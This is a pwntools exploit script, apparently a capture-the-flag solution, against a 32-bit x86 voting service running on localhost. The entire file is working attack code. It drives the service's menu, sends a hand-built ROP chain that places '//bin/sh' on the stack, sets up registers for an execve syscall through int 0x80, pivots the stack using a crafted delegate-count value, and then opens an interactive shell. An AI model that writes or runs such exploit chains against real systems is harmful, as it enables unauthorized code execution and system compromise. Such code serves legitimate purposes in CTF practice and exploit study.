#!/usr/bin/env python3
from pwn import *
import sys, os
 
# 32-bit x86 target -> p32() is the natural word size, int 0x80 syscalls, etc.
context(arch='i386', os='linux')
# context.log_level = 'debug'   # uncomment to see all bytes sent/received
 
 
def vote(io, pl):
    io.recvuntil(b':\n')
    io.sendline(b'test')
 
    io.recvuntil(b':\n')
    io.sendline(b'1')
 
    io.recvuntil(b':\n')
    io.sendline(b'test2')
 
    io.recvuntil(b'-in\n')
    io.sendline(b'4')
 
    io.recvuntil(b'?\n')
    io.sendline(pl)
 
 
if len(sys.argv) == 1:
    io = remote('localhost', 1337)
    #input('[]')
else:
    io = remote('localhost', 1337)
 
pl = b'BBBB'
 
# -----BEGIN SHITTY ROP CHAIN-----
 
# Get stack pointer to write null later and store it in ebp
pl += p32(0x0806f521)  # pop ecx ; pop ebx ; ret
pl += p32(0x0806d045)  # add esp, 4 ; pop ebx ; pop esi ; ret
pl += b'CCCC'
pl += p32(0x080bb5f5)  # push esp ; and al, 0xc ; call ecx
pl += b'DDDD'
pl += p32(0x08050012)  # mov eax, ebx ; pop ebx ; ret
pl += b'EEEE'
pl += p32(0x080583a8)  # xchg eax, ebp ; ret
 
# Get a stack pointer to //bin/sh into ebx
pl += p32(0x0806f521)        # pop ecx ; pop ebx ; ret
pl += p32(0x080a5bfa // 2)   # ecx <- pop eax ; pop ebx ; pop esi ; pop edi ; ret
pl += b'FFFF'
pl += p32(0x08048ddc)        # add ecx, ecx ; ret
 
pl += p32(0x080bb5f5)  # push esp ; and al, 0xc ; call ecx
# ebx <- esp
pl += b'//bin/sh'
 
# Add to stored stack pointer and store the null
pl += p32(0x080583a8)                    # xchg eax, ebp ; ret
pl += (p32(0x08096717) + b'GGGG') * 3    # add eax, 0xc ; pop edi ; ret
pl += (p32(0x08096703) + b'GGGG')        # add eax, 8 ; pop edi ; ret
pl += p32(0x0807bfd1)                    # mov dword ptr [eax], edx ; ret
 
# Null out ecx
pl += p32(0x08054f20)  # xor eax, eax ; ret
pl += p32(0x0804a1f5)  # pop esi ; ret
pl += p32(0x08048008)  # -> 0
pl += p32(0x080e6aad)  # xchg eax, ecx ; or cl, byte ptr [esi] ; adc al, 0x41 ; ret
 
# Set eax to 0xb
pl += p32(0x08054f20)  # xor eax, eax ; ret
pl += p32(0x08096372)  # add eax, 0xb ; pop edi ; ret
pl += b'HHHH'
 
# Do our syscall
pl += p32(0x08049b81)  # int 0x80
 
# Fill up our heap buffer
pl = pl.ljust(0x100, b'A')
 
# This is to pivot down the stack some to our delegate count
pl += p32(0x0805a8a3)  # add esp, 0xc ; pop ebx ; pop esi ; pop edi ; pop ebp ; ret
 
# Delegate count acts as pivot to rop chain
pl += p32(0x0809f6f4 * 10 - 1)  # pop ebp ; cld ; leave ; ret
 
# -----END SHITTY ROP CHAIN-----
 
vote(io, pl)
 
for i in range(99):
    # Trump 2016
    vote(io, ('trump%u' % i).encode())
 
io.interactive()
 
